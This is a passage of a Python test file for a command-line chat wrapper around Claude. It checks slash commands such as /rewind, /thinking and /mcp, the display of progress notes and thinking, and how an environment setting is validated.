            lambda _n: False,
        )
        with written() as lines:
            assert ours.do("/mcp reconnect docs") is commands.Did.NOTHING
            assert ours.do("/mcp") is commands.Did.DONE
        assert len(lines) == 1


class ChatDoersTest(LineModeTest):
    def test_a_chat_asks_for_thinking_and_rewinds_files_to_a_prompt(self):
        result = self.chat("fix it\n/rewind\n1\ny\n/thinking on\n/btw sure?\n")
        assert result.returncode == 0, result.stderr
        requested = self.requested()
        assert requested[0] == {"thinking": "omitted"}
        # The id the prompt was given under is the one rewound to
        (rewound,) = [one["rewound"] for one in requested if "rewound" in one]
        assert re.fullmatch(r"[0-9a-f-]{36}", rewound)
        assert {"thinking": "summarized"} in requested
        out = result.stdout
        assert "#   1. fix it" in out
        assert "#   /proj/notes.txt" in out
        assert "files put back, the conversation goes on as it is" in out
        assert re.search(
            r"claude   aside\n\| Aside: sure\?|claude   aside +Aside: sure\?", out
        )
        # Every one of them is the chat's, none reached claude as a prompt
        transcript = self.transcripts_of_fake()
        assert [entry["message"]["content"] for entry in transcript] == ["fix it"]

    def test_a_chat_shows_progress_notes_and_the_thinking_once_asked(self):
        result = self.chat("think\n/thinking on\nthink again\n")
        assert result.returncode == 0, result.stderr
        out = result.stdout
        # The notes claude writes between its calls, then its thinking,
        # and the note it wrote after it
        assert re.search(r"claude   progress +Looked under updates\n", out)
        assert re.search(r"claude   thinking +Looked under summarized\n", out)
        assert re.search(r"claude   progress +Noted under summarized\n", out)
        assert self.requested() == [
            {"thinking": "omitted"},
            {"thinking": "summarized"},
        ]

    def test_the_setting_shows_the_thinking_from_the_start(self):
        result = self.chat("think\n", CLAUDE_AIRLOCK_THINKING="1")
        assert result.returncode == 0, result.stderr
        assert re.search(r"claude   thinking +Looked under summarized\n", result.stdout)
        assert self.requested() == [{"thinking": "summarized"}]

    def test_the_setting_shows_it_live_at_a_terminal_alone(self):
        # Where nothing is written again in its place, a file here: the
        # notes alone, the default or not
        for chosen in ({}, {"CLAUDE_AIRLOCK_THINKING": "live"}):
            result = self.chat("think\n", **chosen)
            assert result.returncode == 0, result.stderr
            out = result.stdout
            assert re.search(r"claude   progress +Looked under updates\n", out)
            said = [line for line in out.splitlines() if line.startswith("# chat")]
            assert not [line for line in said if "thinking" in line], said
            assert self.requested()[-1] == {"thinking": "omitted"}
        # Anything else is refused, before a session starts
        refused = self.chat("think\n", CLAUDE_AIRLOCK_THINKING="yes")
        assert refused.returncode != 0
        assert "CLAUDE_AIRLOCK_THINKING must be 0 or live or 1" in refused.stderr

    def transcripts_of_fake(self) -> list[dict]:
        path = self.environment()["FAKE_TRANSCRIPT"]
        with open(path) as transcript:
            entries = [json.loads(line) for line in transcript]
        return [entry for entry in entries if entry["type"] == "user"]
